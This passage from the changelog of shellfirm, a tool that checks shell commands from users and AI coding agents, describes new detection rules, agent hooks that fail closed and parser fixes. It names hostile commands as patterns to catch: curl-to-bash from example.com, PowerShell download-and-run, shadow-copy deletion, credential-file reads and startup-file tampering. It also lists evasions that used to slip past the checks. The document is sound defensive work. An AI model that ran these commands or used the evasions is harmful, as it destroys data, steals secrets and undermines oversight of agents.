  writing a shellfirm config-location variable into a startup or auto-load
  file (`.bash_aliases`, `.zshrc.local`, `.envrc`, mise config) still ask.
- **Fewer false alarms from specific checks.**
  - Project dependency and tool caches (`rm -rf node_modules`, `__pycache__`,
    `.mypy_cache`, `.next`, `.venv`, lockfiles beside them, `npx rimraf
    node_modules`, `find . -name __pycache__ -exec rm -rf {} +`) are not
    asked about when every operand is one of them, written as a relative
    path. A home or absolute path, a variable, a symbolic link on the way, a
    `cd -` / `popd` / `pushd` before it, or `sudo` / `doas` keeps the prompt.
  - `chmod 600 .env` (owner-only mode on one project dotfile) is not asked.
  - Git: `git merge --no-ff`, `git cherry-pick <commit>`, `git stash pop`,
    `git worktree add`, `git rebase --continue`, `git submodule update
    --init` and an annotated `git tag -a -m` are routine; `--abort`,
    `--skip`, `stash drop`, `worktree remove`, `worktree add -B` and the same
    commands run as another user still ask.
  - Dry runs are recognised only when they really are one (the last value
    wins, and a dry-run word that is the value of the option before it does
    not count): `rsync -n`, `git push|clean -n`, `docker compose --dry-run`,
    `npm unpublish --dry-run`, `mongorestore --dryRun`, `az storage
    delete-batch --dryrun`, `kubeadm reset --dry-run`, `helm uninstall
    --dry-run`, `pg_resetwal -n`, `dotnet ef … --dry-run`, `zfs destroy -n`,
    `lvremove|vgremove|pvremove --test`.
  - Read-only forms: `parted /dev/sdX print`, `cryptsetup luksDump|isLuks`,
    `pg_restore --clean` that only writes the script (no `-d`), `curl … |
    python3 -m json.tool`, and `psql` reading a SQL file that only uses
    display meta-commands.

### Added

- New checks: `gh gist create|edit` of a secret file
  (`exfil:upload_secret_file`), `lvreduce` (`fs:lvm_operations`), `docker
  compose rm -v` (`docker:compose_rm_volumes`), SQL that calls a function
  with a side effect such as `lo_unlink`, `pg_file_write` or `dblink_exec`
  (`database:side_effect_function`), and psql meta-commands that write a
  local file, `\copy … TO FILE`, `\o`, `\w`, `\g`
  (`psql:client_file_write`).
- Agent self-protection treats more writes like `cp`: `cargo test --
  --logfile FILE`, `cargo … --target-dir DIR`, `psql -o|-L FILE`, and the
  local destination of `docker|podman cp`, `docker container cp` and
  `kubectl cp`. A `python -c` one-liner that reaches a protected file through
  an alias or an escaped name is caught.

## 0.4.0

The 0.4.0 release. It is a large release: project and org policies are
enforced, the AI-agent hooks cover
more tools and fail closed, the parser follows far more shell forms, and every
command reports problems instead of hiding them. Read
[Upgrading from 0.3.10](#upgrading-from-0310) first.

### Upgrading from 0.3.10

Upgrading the package (npm, Homebrew, cargo) only replaces the binary. shellfirm
does not migrate a 0.3.10 setup by itself: follow these steps once, then check
the table below for what may break.

1. **Restart your shells:** `exec $SHELL` in every open terminal (or open new
   ones). New bash, zsh and fish shells load the new hook (`HOOK_VERSION` 14)
   automatically, because the rc file only has a loader line (`eval
   "$(shellfirm init bash)"`, `shellfirm init fish | source`). A shell that
   was open during the upgrade keeps running the 0.3.10 hook, which still
   checks commands, but `shellfirm doctor` in it reports `[XX] session … has
   NOT loaded the shellfirm hook`.
2. **elvish, xonsh and nushell users:** 0.3.10 pasted the whole hook into the
   rc file (`rc.elv`, `.xonshrc`, `config.nu`), and that hook does not protect
   you (see the table). Run `shellfirm init <shell>` and answer `y` (to
   `Modify this file?`, or to `Also add the hook for: nushell, elvish, xonsh?`
   when you run plain `shellfirm init`): it replaces the pasted hook with a
   loader line. Then restart that shell.
3. **Re-run `shellfirm connect <agent>` for each agent you connected**
   (`claude-code`, `cursor`, …). It upgrades the hook in place and writes a
   backup first (`settings.json.shellfirm-bak-<time>`). The 0.3.10 hook line
   keeps working until you do, and `shellfirm status` shows it as
   ``claude-code (user): hook yes, file tools no, fail-closed no, MCP no (not covered: PowerShell, Monitor) (legacy hook: re-run `shellfirm connect` to upgrade)``.
   Restart running agent sessions afterwards.
4. **CI scripts and git hooks that run `shellfirm check`:** a risky command now
   exits **10** (`ask`) or **11** (`deny`), **2 is a usage error**, and the
   report is on **stdout** (0.3.10: exit 2, report on stderr). A gate that
   tests for exit 2 lets every risky command through. Test for any non-zero
   exit, or use `--fail-on`:

   ```sh
   # before (0.3.10)
   shellfirm check -c "$cmd" --exit-code; [ $? -eq 2 ] && exit 1
   # after (0.4.0)
   shellfirm check -c "$cmd" --exit-code || exit 1      # ask or deny
   shellfirm check -c "$cmd" --fail-on high || exit 1   # High and above (a deny always fails)
   ```

   See [Exit codes](docs/check.md#exit-codes).
5. **Turn on the new default groups.** Settings saved by 0.3.x list the check
   groups of that time in `enabled_groups` (its setters wrote the whole file),
   so the groups added since, `shell` (`curl … | bash`) and `exfil`, stay off.
   `shellfirm status` shows them with the command to enable them:
   ``Not enabled:         docker, exfil, shell (default groups; enable: `shellfirm config groups --enable docker --enable exfil --enable shell`)``
   (a group you disabled yourself, `docker` here, is listed too: leave it out
   of the command). See [Where settings live](docs/config.md#where-settings-live).
6. **Verify** with `shellfirm doctor` (in a new shell: it checks that commands
   really go through shellfirm; `[!!] groups` repeats step 5) and
   `shellfirm status` (hooks, agent integrations, groups).

`shellfirm --version` (and the `version` in JSON and audit records) says
`0.3.10` until the 0.4.0 release is published; that is expected for a build
from source before the release.

#### What breaks and how to fix it

The "what you see" column is real output of the 0.4.0 binary with a 0.3.10
setup.

| Change | Who is affected | What you see | Fix |
| --- | --- | --- | --- |
| `check` exit codes: risky = 10 (`ask`) / 11 (`deny`), 2 = usage error (0.3.10: 2 = risky) | CI jobs, pre-commit hooks and scripts that run `shellfirm check --exit-code` | `shellfirm check -c 'git push -f origin main' --exit-code` exits 11 (0.3.10: 2), so a gate that fails only on 2 passes it | Test `!= 0`, or use `--fail-on <severity>` (step 4). [Exit codes](docs/check.md#exit-codes) |
| `check` prints its text report on stdout (0.3.10: stderr) | Scripts that read the report from stderr | stderr is empty; `1 risky pattern(s) matched:` and the rest are on stdout | Read stdout, or use `--format json`. [Exit codes](docs/check.md#exit-codes) |
| `check --format json`: `allowed` is `true` only for `decision: allow`; `schema_version: 2`; new keys `decision`, `version`, `shell`, `not_applied`, `skipped_missing_paths` | JSON consumers | `git rebase -i HEAD~3`: `{"allowed":false,"decision":"ask","schema_version":2,"severity":"Medium"}` (0.3.10: `{"allowed":true}` with the matched rules) | Key on `decision` (`allow` / `ask` / `deny`). [JSON](docs/check.md#json---format-json) |
| `check --strict` exits 78 when the settings, custom checks or an applicable policy have errors or warnings | CI jobs that use `--strict` | ``shellfirm: strict: invalid settings file …/settings.yaml: challenge: unknown variant `Bogus`, expected one of `Enter`, `Math`, `Yes` at line 1 column 12``, exit 78 instead of 10 / 11 | Fix the reported file (`shellfirm config edit`, `shellfirm policy validate`). [Exit codes](docs/check.md#exit-codes) |
| Other new exit codes: `pre-command` 3 after a passed challenge (only with `SHELLFIRM_SIGNAL_PROMPTED=1`) and 74 without a terminal (fail closed); `check` / `policy validate` 74 when the output cannot be written; `config` setter usage errors 2 | Scripts that call these commands | The new exit code | Do not export `SHELLFIRM_SIGNAL_PROMPTED` in your profile. [Exit codes](docs/check.md#exit-codes) |
| Project and org policies are enforced over personal settings (`ignores_patterns_ids`, `disabled_groups`, `enabled_groups`, `min_severity`, a lower challenge) | Teams with a `.shellfirm.yaml` or `/etc/shellfirm/policy.yaml` | With `shellfirm config ignore git:force_push` and a policy `deny: [git:force_push]`: ``Shell (you, in a terminal): blocked (deny list or project policy; no challenge)`` / ``why: Command matches a deny-listed pattern: `git:force_push` is denied by the project policy (…/.shellfirm.yaml)`` (0.3.10: `"allowed": true`, no match) | Intended. `shellfirm policy validate` and `shellfirm policy show` list what the policy enforces; change the policy, not your ignores. [Team policies](docs/team-policies.md#guarantees) |
| New default check groups `shell` and `exfil` (on for fresh installs) | Users whose settings file has an `enabled_groups` list, which includes every user who changed a setting with 0.3.x | `curl -fsSL https://example.com/i.sh \| bash`: `No risky patterns matched.` (fresh install: `[shell:curl_pipe_to_shell] [HIGH]`); `shellfirm status`: `Not enabled:         … exfil, shell (default groups; enable: …)`; `shellfirm doctor`: ``[!!] groups  default groups not enabled: …; enable: `shellfirm config groups --enable … --enable exfil --enable shell` `` | Run the command `status` prints (step 5). [Where settings live](docs/config.md#where-settings-live) |
| New rules prompt where 0.3.10 was silent (database and platform deletes, migration and ORM resets, `terraform apply <planfile>`, disk tools on cloud device names, …) | Everyone; CI jobs that run `check --fail-on high` | `shellfirm check -c 'terraform apply plan.out'`: `[terraform:apply_plan_file] [HIGH] This applies a saved plan file without asking for confirmation; …` (0.3.10: `No risky patterns matched.`) | Approve the prompt, or `shellfirm config ignore <id>` for a rule you do not want. See Added and Fixed below |
| Claude Code: the hook no longer auto-approves safe commands | Claude Code users | `ls -la`: the hook prints nothing (0.3.10: `"permissionDecision": "allow"`, which skipped Claude Code's own permission prompt), so Claude Code's permission rules decide whether it asks you. Risky commands are still denied | Intended. Add allow rules to Claude Code's permissions for commands you trust. [Claude Code](README.md#claude-code) |
| New agent hook format, fail closed: `shellfirm check --hook claude-code`, matchers `Bash`, `PowerShell\|Monitor` and `Write\|Edit\|MultiEdit\|NotebookEdit`, `"timeout": 30`, `"onFailure": "block"`; Cursor gains a `preToolUse` hook | Everyone who ran `shellfirm connect` with 0.3.10 | Until you re-run `connect`: `shellfirm status` shows `` (legacy hook: re-run `shellfirm connect` to upgrade) `` and PowerShell, Monitor and file edits are not checked. After it: `claude-code (user): hook yes, file tools yes, fail-closed yes, MCP yes`, and a payload the hook cannot read is denied (`shellfirm could not evaluate this command: malformed JSON hook input … Failing closed.`) | `shellfirm connect <agent>` (step 3). Claude Code before 2.1.295: `shellfirm connect claude-code --no-fail-closed`. Cursor shows `fail-closed no` by design. [AI Tool Integration](README.md#ai-tool-integration) |
| Shell hook protocol `HOOK_VERSION` 14 | Every terminal that was open during the upgrade | The old hook keeps checking commands, but `shellfirm doctor` in that shell says ``[XX] session  this bash session has NOT loaded the shellfirm hook: commands typed here are not checked. … start a new one: `exec bash` `` | `exec $SHELL`, or open a new terminal (step 1). [Shell support](README.md#shell-support) |
| The 0.3.10 elvish / xonsh / nushell hook pasted into the rc file | elvish, xonsh and nushell users | elvish: `Multiple parse errors in ~/.config/elvish/rc.elv: 4:28: if (not ?(which shellfirm &>/dev/null)) {`; nushell: `Error: nu::shell::column_not_found`; xonsh: the challenge appears but the command runs after you cancel it. In all three a risky command runs (the same with 0.3.10). `shellfirm status` still says `installed` for these shells | `shellfirm init <shell>`, answer `y`, restart the shell (step 2). [Shell support](README.md#shell-support) |
| Audit records: one record per decision, written after the outcome, `schema_version: 4` (new `version` field), `user` from the real uid | Tools that read `audit.log` | New fields; older records stay readable (`shellfirm audit show`) | Read `schema_version`. [Audit log](docs/audit.md) |
| `SHELLFIRM_CONFIG_DIR` sets the configuration directory for every command | Users who export it | A missing directory is a usage error (exit 2) for commands; the shell hook warns once and uses the default directory | Point it at an existing directory, or `unset SHELLFIRM_CONFIG_DIR`. [Where settings live](docs/config.md#where-settings-live) |

Other changes you may notice (not breaking; no action needed):

- After a passed challenge, one line `✓ approved — running: <command>`
  (`shellfirm config approved-notice off` turns it off).
- `shellfirm init --yes` sets the recommended Balanced level (`min_severity:
  Medium`) when the settings do not choose a level; `init --uninstall`
  removes a settings file it wrote.
- In zsh without `setopt interactivecomments` and in bash with `shopt -u
  interactive_comments`, `#` in a typed line is an argument, not a comment,
  and it is checked as one.
- A SQL file over about 6 MB given to a client (`psql -f F`) can be Medium
  (`database:sql_from_file`, `took too long to check`) at the default 400 ms
  impact budget; raise it with `shellfirm config impact-budget 2000`.
- `shellfirm status` shows `fail-closed no` for Cursor: Cursor's
  `failClosed` would block every safe command, so `connect cursor` leaves it
  off.

### Breaking

- Project policies (`.shellfirm.yaml`) and the new org policy
  (`/etc/shellfirm/policy.yaml`, plus `SHELLFIRM_ORG_POLICY`) are enforced.
  Their `deny`, `overrides` and `checks` can no longer be weakened by personal
  `ignores_patterns_ids`, `disabled_groups`, `enabled_groups` or
  `min_severity`. Nested policies merge up to the outermost repository root,
  and a command aimed at another repository (`git -C repo`, `cd repo && …`,
  path arguments) gets that repository's policy and `context`.
- `check --format json`: `allowed` is `true` only for `allow`;
  `schema_version: 2`.
- `check` text goes to stdout; `check --strict` exits 78;
  `SHELLFIRM_CONFIG_DIR` sets the configuration directory for every command
  (`--config-dir` wins; a missing directory is a usage error, exit 2).
- `connect claude-code` installs matcher `Bash|PowerShell|Monitor`, a
  file-tool group and `timeout` / `onFailure: block` (`--no-fail-closed`
  removes it for older Claude Code). `connect cursor` adds a `preToolUse`
  hook for `Write|Delete`.
- The `shell` group (remote scripts piped into a shell) and the `exfil`
  group are enabled by default. A settings file with an `enabled_groups`
  list (every 0.3.x settings file a setter wrote) keeps its list:
  `shellfirm status` shows the default groups it leaves off and the command
  that enables them.
- Audit records: one record per decision, written after the outcome; `user`
  comes from the real uid.

### Added

- **Around the challenge**
  - After a passed challenge in a terminal, one dim line:
    `✓ approved — running: helm uninstall web` (ASCII: `ok: approved,
    running: helm uninstall web`; no colour with `NO_COLOR`). A long command
    is cut in the middle to the real terminal width, so its end stays
    visible, and `…` appears only when something was cut. A multi-line
    command shows its first line and `(+N lines)`. The line goes to the
    terminal, never to stdout, and never appears in the agent hooks or MCP.
    `wrap` prints `✓ approved — sending to psql…`.
  - One time budget per command for the impact measurement (`find` / `du`
    per path, `git`, `docker`, `kubectl` queries), `blast_radius_budget_ms`.
    See Changed for how it is spent.
  - A transient `shellfirm: checking impact… (Ctrl-C cancels)` line when the
    measurement passes 200 ms in the shell hook (`shellfirm: checking
    <file>…` while a SQL file is read). It is erased before the banner and
    not shown under `TERM=dumb`. Ctrl-C there cancels the command at once
    (the running `find` / `du` / `git` is stopped, whatever the budget) and
    writes a `cancelled` audit record.
- **Commands**
  - `shellfirm policy show` and `policy validate` (`--strict`, `--format
    json`).
  - `shellfirm status` (`--format json`) and `shellfirm doctor`.
  - `shellfirm audit show` filters and formats; `audit clear --yes`.
  - `shellfirm config reset --yes`, `config edit`, `config approved-notice
    on|off`, `config impact-budget <ms>`, `config context …` and `config
    escalation …`.
  - `--config-dir DIR` for `status`, `config` and `audit` (as for `check`).
  - `check --strict`, `--fail-on`, `--list` (with policy checks),
    `--no-context`, and `--hook claude-code | cursor`.
- **Checks**: 496 built-in checks in 23 default groups (see the
  [check catalogue](docs/checks/README.md)). New among them:
  - Windows: `rd` / `rmdir` / `del /s` (also `/s/q`) and PowerShell
    `Remove-Item -Recurse` (and its aliases, `-Path:`, `-Recurse:$true`,
    `${env:…}`) on a drive root, the user profiles, a profile's top folders
    or the Windows directory, also piped (`Get-ChildItem C:\ -Recurse |
    Remove-Item`) (Critical); `format D:` / `format /q D:`, `Format-Volume`,
    `Clear-Disk` (Critical); deleting shadow copies or backups (`vssadmin
    delete shadows`, Critical); turning Windows Defender off (High);
    PowerShell download-and-run (`irm … | iex`, `(New-Object
    Net.WebClient).DownloadString(…)`, piped into `powershell -`) and
    `-EncodedCommand` (any `-e…` abbreviation, `/enc`, the `:` form), the
    Windows LOLBin downloaders `certutil` / `bitsadmin` / `mshta` /
    `regsvr32`, clearing the event logs (`wevtutil cl`, `Clear-EventLog`),
    and turning the Windows firewall off (`netsh advfirewall set … off`,
    `Set-NetFirewallProfile -Enabled False`) (High / Critical); disabling
    macOS protections (`csrutil disable`, `spctl --master-disable`) and a
    catch-all `iptables -A INPUT -j DROP` that locks out SSH (High); more
    backup-destruction forms (WMI/CIM `Win32_Shadowcopy` delete, `vssadmin
    resize shadowstorage`, `bcdedit … recoveryenabled No`, and macOS
    `tmutil delete` / `deletelocalsnapshots`) (Critical). `cmd /c "…"` (also
    `/c"…"`) and `powershell.exe -Command` /
    `powershell "…"` payloads are checked, and lines with Windows paths
    (`C:\Users\dev`) are also read with `/` separators, so the backslashes
    are not lost.
  - macOS and disks: `diskutil eraseDisk` / `zeroDisk` / `apfs deleteVolume`,
    `/dev/disk*` device names in every disk check, output written straight
    onto a disk device (also with `tee` / `cp`), `nvme format`, and the
    Windows `diskpart /s` / `Remove-Partition` (Critical; `diskutil
    secureErase freespace` is not flagged). Cloud teardown: `aws s3api
    delete-bucket` / `delete-objects`, `cdk destroy`, Serverless / SAM /
    Amplify / SST removal, `podman system reset` and `podman volume prune`
    (High). `bash.exe -c …` and `wsl …` payloads are analyzed like the
    native command.
  - Secrets (Medium, so an AI agent is asked first): reading a private key or
    a credentials file (`cat`, `grep`, `rg`, `jq`, `openssl`, `pbcopy <`,
    `Get-Content`, cmd `type`, copying it somewhere; `~/.ssh/id_*` and other
    key names (including any non-public file under `~/.ssh`, e.g.
    `~/.ssh/work`), `~/.aws/credentials` and the SSO cache, `.netrc`,
    `.git-credentials`, `~/.kube/config` (and `config-*`), `.pgpass`,
    `.my.cnf`, `~/.vault-token`, `~/.oci`, the `gh` and AI-CLI token files,
    SSH host keys (`/etc/ssh/ssh_host_*_key`), `/etc/kubernetes/admin.conf`,
    the in-cluster service-account token, `/proc/*/environ`, wallets,
    `/etc/shadow`, …, with editors (`vim`) counted too; public keys,
    `~/.ssh/config` and `.env` files, and commands that print nothing
    (`sed -i`, `grep -q` / `-l`, `openssl … -noout`) are not flagged),
    printing a live token or secret (`gh auth token`, `gh auth status
    --show-token`, `gcloud auth print-access-token`, `aws configure get
    aws_secret_access_key`, `aws secretsmanager get-secret-value`, `aws sts
    assume-role`, `aws iam create-access-key`, `aws ecr get-login-password`,
    `kubectl config view --raw`, `kubectl get secret -o yaml`, `az account
    get-access-token`, `heroku config`, `terraform output -raw`, `pulumi …
    --show-secrets`, `npm config get …_authToken`, `op read` / `op item get`, …), and
    searching the home
    directory or the whole machine for keys and wallets (`find ~ -name
    'id_rsa*'`, `locate id_rsa`, `trufflehog filesystem ~`). Each suggests
    what to run instead.
  - Claude Code's `Read` tool is checked too: `shellfirm connect claude-code`
    adds a `Read` hook, and reading a private key or a credentials file with
    it asks first, like `cat`.
  - Infrastructure: HashiCorp and backup tools, Kubernetes node and
    control-plane operations (`kubectl debug node/…`, `kubectl taint …
    :NoExecute`), `istioctl uninstall --purge`, `cilium uninstall`, `argocd
    app sync --prune`, `argocd app delete`, `argocd cluster rm`; Vault auth /
    policy / token removal, `vault kv delete` (Medium), `vault operator raft
    remove-peer`.
  - Databases: MySQL `DELETE IGNORE` / `LOW_PRIORITY` / `QUICK` and
    multi-table `DELETE t FROM t` without a filter, `SET SQL_SAFE_UPDATES =
    0`; migration and ORM resets (`dotnet ef database drop` / `update 0`,
    `mix ecto.rollback --all`, golang-migrate `down -all`, `goose down-to 0`,
    `flask db downgrade base`, Django `flush` and `migrate app zero`);
    `redis-cli --scan … | xargs redis-cli del`.
  - Hosting platforms: `supabase db reset` (Medium; Critical with
    `--linked` / `--db-url`), `supabase projects delete`, `firebase
    firestore:delete` (`--all-collections` Critical), `firebase
    database:remove` (`/` Critical), `firebase projects:delete`, `firebase
    hosting:disable`; Cloudflare `wrangler d1 delete`, `wrangler kv namespace
    delete`, `wrangler r2 bucket delete`, and SQL run with `wrangler d1
    execute --remote --command` (checked as SQL); `neonctl projects delete` /
    `branches delete`, `pscale database delete` / `branch delete`, `turso db
    destroy`, `railway down` / `railway delete` (in the `heroku` group, with
    the other hosting platforms).
  - Disks: `sgdisk --zap-all` / `-Z` / `-o`, `blkdiscard` and `mdadm
    --zero-superblock` (Critical).
  - git and GitHub: GitHub API deletes; `git push --prune` (High: deletes the
    remote branches that have no local counterpart, with `--all` every other
    branch); `git:force_push_unknown_target` (High) for a
    `--force-with-lease` push whose target is only known when the line runs.
  - Security: reverse shells and exfiltration, lock-outs, and a shell command
    from an AI agent that replaces, moves or links over, deletes or appends
    to a shell startup file (`cp f ~/.bashrc`, `mv f ~/.zshrc`, `install`,
    `ln -sf`, `rm ~/.bashrc`, `echo … >> ~/.zshrc`, `tee -a`, fish
    `config.fish`): `shellfirm-self:rc_file_edit` (High), like the
    file-editing tools and `sed -i` already were; reading one is not asked.
    `echo alias ls=rm >> ~/.bashrc` is named for what it is
    (`fs:startup_alias_replaces_command`, High).
  - `shell:nesting_too_deep` and `shell:function_depth_limit` (see Changed
    and Fixed).
- **SQL files**: `sqlcmd -i` files are read like the other clients' files:
  `!!cmd` / `:!! cmd` lines are checked as shell commands, `:r FILE`
  includes are followed and `GO` ends a batch. The scan stops at the first
  Critical statement (the banner says `scan stopped at the first Critical
  statement`) when no deny list or policy check could still match.
- **Agents**: self-protection for shellfirm's own and the agents' settings,
  persistence files, agent instruction files and the org policy; MCP tools
  take `cwd` and carry `version`.
- **Audit**: user, host, cwd, git repo / branch, `escalation_reasons`,
  `deny_reason` and `policy_sources`, secret redaction, an 8 KiB command cap
  with a hash, rotation (`audit_max_files`), and the shellfirm `version` in
  every record.

### Changed

- The impact measurement has one budget for the **whole command**: `check`
  (text and JSON), the agent hooks and MCP no longer spend it once per view.
  The second and third views reuse the first answers, so every view shows
  the same text. The context lookups (git branch, kube context) run first
  and count against it. `check --config-dir DIR` uses DIR's
  `blast_radius_budget_ms`, and audit rotation uses the `audit_max_files` of
  the log's own directory. Values above 5000 ms are used as 5000, with a
  warning.
- Impact wording: a count that stopped early is a stated lower bound,
  `Deletes 3 paths (a, b, c) with more than 120,000 files (stopped
  counting)`, for a single folder too (`more than N files (stopped counting;
  size not computed: took too long)`). When the budget was already spent,
  the text says `skipped, no time left` instead of `took too long`. Only the
  missing part is named (`file count not computed` when the size is known),
  exact counts read `41 files` (no `~`), and an empty file is `0 B`.
- Shell hooks follow function calls with a budget, check code run from
  prompt hooks, fall back to the default location for an invalid
  `SHELLFIRM_CONFIG_DIR`, and show the line as typed in the banner and the
  audit log. In bash and zsh the functions a line calls are sent with it as
  definitions, so the check binds each call's arguments itself (`shift`,
  `set --`, any depth). Every call, on the line or in a body, counts against
  one budget (64 functions, 64 KB, 16 KB for one body); past it the line
  gets the Medium `shell:function_depth_limit` challenge ("This calls a
  shell function too large or too deeply nested for the shell hook to read
  ahead") instead of a silent skip. A function over 16 KB that was loaded
  from a file (nvm, sdkman, conda) is treated like a program on PATH: its
  arguments are checked, its body is not read, so `nvm use 18` is not
  prompted.
- A recursive delete of a folder that holds uncommitted or untracked work
  (git cannot bring it back) is High, so a relaxed `min_severity` still
  asks; committed or regenerable folders (`src` with everything committed,
  `node_modules`, `build`) stay as they were.
- `kubectl rollout restart` is Medium on a non-production context, and
  `kubectl delete pod NAME` is Medium (its controller recreates it), not a
  High agent deny; `--force` / `--grace-period=0` stays High.
- Check regexes are anchored at the command name (`mygit push -f`, `xdocker
  system prune` no longer match; `sudo docker …` still does).
- `database:sql_from_file` names the real client in its hint (`shellfirm
  wrap sqlcmd …`), says `file too large to check (N MiB)` for a file over
  16 MiB, and `took too long to check` when reading the files outlasts the
  time budget (still Medium: it fails closed).
- Escalation reasons credit only the policy file whose `context` really
  applies (not an empty `version: 1` file, not an escalation below the
  default), with the same text whether the command runs inside the
  repository or is aimed at it (`git -C DIR`, `cd DIR && …`, path
  arguments). `policy show` lists a no-effect `context.escalation` value as a
  note, not as effective policy.
- `wrap sqlcmd` says `checking statements ending with ';' or a GO line on
  Enter`.
- `check` explains why a matched check does not apply (`not_applied`:
  ignored, below `min_severity`, path missing) and what the shell hook would
  do (`shell`).
- Settings setters write sparse YAML atomically under a lock, keep comments
  and unknown keys, and validate ids and groups with suggestions. An invalid
  settings file is never overwritten.
- Custom checks: an `alternative` that would itself trigger a built-in check
  at the same or a higher severity is reported (exit 78 under `check
  --strict`), like the built-in checks' own test. Ids, empty alternatives
  and subdirectories are validated.
- Output: one colour rule for the whole tool, an ASCII fallback under a
  non-UTF-8 locale, a closed pipe exits 0 and a full disk exits 74.
  `doctor`, `status` and `check` reports are word-wrapped to the terminal
  width with a hanging indent (no word is split across lines); piped or
  redirected output is not wrapped.
- TUI (`shellfirm config`): accessible focus markers, scrolling tabs, ASCII
  mode. The custom-check wizard wraps field errors inside the dialog, clears
  a stale save error after an edit, and hides the caret under a dialog. Cut
  text ends with `…`.
- Contributing: the library's prefilter tests skip hidden files in
  `tests/checks/` (macOS `._*` metadata) and name a file they cannot read;
  `build.rs` rejects an empty `test` or one that matches every command; the
  anchoring test also looks inside `(?i:…)` groups and does not accept `\b`
  before a command name; the CI rustfmt job is required; the catalogue is
  regenerated with `make catalogue` everywhere.
- The minimum supported Rust version is 1.88.

### Fixed

- **Parser: commands that slipped through or raised a false alarm**
  - zsh and fish forms, `${VAR:-default}`, `shift`, `bash -c '…' _ ARG`,
    `xargs` / `parallel`, scripts written and then run on the same line, and
    SQL files read by database clients.
  - A command's own assignments reach the child shell it starts (`D=~ sh -c
    'rm -rf "$D"'`); a `cd` is followed into `bash -c`; `trap -- 'rm -rf ~'
    EXIT`, zsh `function f g () {…}` and links to `/` or `~` (`ln -s / q &&
    rm -rf q/*`) are caught; a folder made earlier on the line (`mkdir -p
    build2 && rm -rf build2`) is not an unknown target; calling one small
    helper many times no longer hits the nesting limit.
  - `rm -rf ~/.*` (and `$HOME/.*`, `~/.??*`) is High, and Critical when
    credentials such as `~/.ssh` are there; `rm -rf "$HOME/$UNSET"` is
    Critical; moving a repository into `/tmp` is High. `rm -rf
    ~/.zcompdump*` is not "a top-level folder of your home", and clearing
    the zsh completion cache and the `compaudit` fix are not prompted.
  - In zsh without `interactivecomments` (its default) and bash without
    `interactive_comments`, `#` in a typed line is not a comment: `rm -rf
    nothere # victim` is checked with `victim` as a target.
  - Variables are tracked in one linear pass; long `cd` chains and
    variable-heavy scripts no longer hit the 30 s agent-hook timeout.
  - Deeply nested command substitutions (`$($($(…)))`, thousands of levels)
    are checked in linear time and never overflow the stack: past the
    nesting limit the line is reported as `shell:nesting_too_deep` without
    reading further down (5,000 levels in well under a second, 50,000 levels
    too). `check`,
    `pre-command`, the agent hooks and the MCP server all answer it, and the
    MCP server answers any request whose handling fails with a JSON-RPC
    error (`-32603`, no verdict, so not an allow) and keeps serving the
    session.
  - Privilege switches reveal their command: `sudo` with glued options
    (`sudo -iu postgres psql -c "DROP DATABASE app"`, `-Hu`, `-su`, `-nu`,
    `-Eu`, `-kiu`, `-uUSER`, `--user=USER`), `doas -u`, `run0 --user`, `sudo
    -R DIR` / `--chroot=DIR`, `sudo -D DIR` / `--chdir=DIR` (relative paths
    are under DIR: `sudo --chdir=/ rm -rf ./etc` is `/etc`), `setpriv
    --reuid=…`, `chpst -u …`, `machinectl shell user@ CMD`.
  - Commands behind a runner are checked like the runner's other commands:
    version managers (`nvm exec 18 …`, `nvm run`, `sdk env exec`, `asdf
    exec`, `pyenv exec`, `mise exec … --`, `rtx exec`, `fnm exec`, `volta
    run`, `conda run`, `direnv exec`), `doppler run --`, `op run --`,
    `infisical run --`, `dotenv --` / `dotenvx run --`, `bundle exec`,
    `railway run`, `devbox run`, `aws-vault exec … --`, `chronic`,
    `caffeinate`, `firejail`, `nix develop -c`, `nix-shell --run`, and any
    unknown program whose words after a lone `--` start with a risky command
    (`xyz -- rm -rf /`; not the paths after `git checkout --`).
  - npm package spellings run the package's command: `npx firebase-tools …`,
    `npx -y firebase-tools@latest …`, `npx supabase@latest …`, `pnpm dlx`,
    `bunx`, `npx netlify-cli …`, `npx vercel@latest …`.
  - Hosting-platform remote runs are read like `ssh host CMD`: `heroku run
    CMD` (one quoted shell line or several words, flags before or after),
    `heroku pg:psql -c / --command SQL`, `fly` / `flyctl ssh console -C /
    --command CMD` and `render ssh SERVICE -- CMD`. The command or SQL is
    checked, it is labelled `remote=heroku:APP` (`fly:APP`,
    `render:SERVICE`), and an app name with a production word (`shop-prod`)
    escalates like a production host.
  - Download-then-run: glued download flags (`curl -fsSLo i.sh … && bash
    i.sh`, `wget -qOi.sh`) are followed to the script that runs. Reading the
    script on the same line (`curl -o s.sh URL && cat s.sh && bash s.sh`,
    `head -1`, `cat s.sh > /dev/null`) no longer lifts the deny; the safe
    alternative is to download and read the script, then run it in a
    separate command. A checksum or signature check lifts the deny only when
    it gates the run: joined with `&&` (`curl -o i.sh URL && sha256sum -c
    i.sh.sha256 && bash i.sh`), or followed by `;` / a newline under `set
    -e`. After `;`, `||`, `|| true`, `&`, a pipe or inside a subshell the
    script runs even when the check fails, so the deny stays.
  - Disks: `mkfs` (any `mkfs.*`, `mke2fs`, `mkswap`) with any options before
    the device (`-F`, `-L data`, `-t xfs`), and `dd of=`, `fdisk`, `sfdisk`,
    `gdisk`, `parted` cover every block-device name: cloud and virtual disks
    (`xvdf`, `vdb`, `nvme1n1`), RAID (`md0`), device-mapper / LVM
    (`mapper/vg-data`, `vg0/data`) and stable names (`disk/by-id/…`).
    `mkfs.ext4 -n` (a dry run) and `dd … of=/dev/null` are not prompted.
  - `terraform apply <planfile>` (also `tofu`, `terragrunt`) applies a saved
    plan without asking, so it is High (Critical in a production workspace;
    an agent is denied), and a destroy plan written and applied on the same
    line (`terraform plan -destroy -out=p && terraform apply p`) is Critical.
    `-target ADDR` / `-var NAME=VALUE` given with a space are not a plan
    file. `terraform -chdir=$ENV` counts as an unknown workspace.
  - Docker: `docker image rm|remove -f`, `docker container rm|remove -f
    $(docker container ls -aq)`, `docker volume remove` and `docker network
    remove` match like `rmi -f`, `rm -f $(docker ps -aq)`, `volume rm` and
    `network rm`. `docker system prune` counts volumes only with
    `--volumes`, volume prune counts only unused volumes, and a `--filter` is
    named in the impact line (`Prunes up to 2 unused volumes (fewer:
    --filter keeps some of them)`).
  - Velero and Argo CD use the current kube context.
- **git**
  - Redirections are not git arguments (`git reset --hard 2>&1`).
  - Computed `git push` targets: a force-push to a target that is the
    current branch (`$(git branch --show-current)` unquoted, `$(git
    rev-parse --abbrev-ref HEAD)`, oh-my-zsh's `$(git_current_branch)` /
    `$(current_branch)` (`ggfl`, `ggpush`, `gpsup`), `-u`, `B=$(git branch
    --show-current); … $B`, `local b=…` with `"${b:=$1}"`, `echo
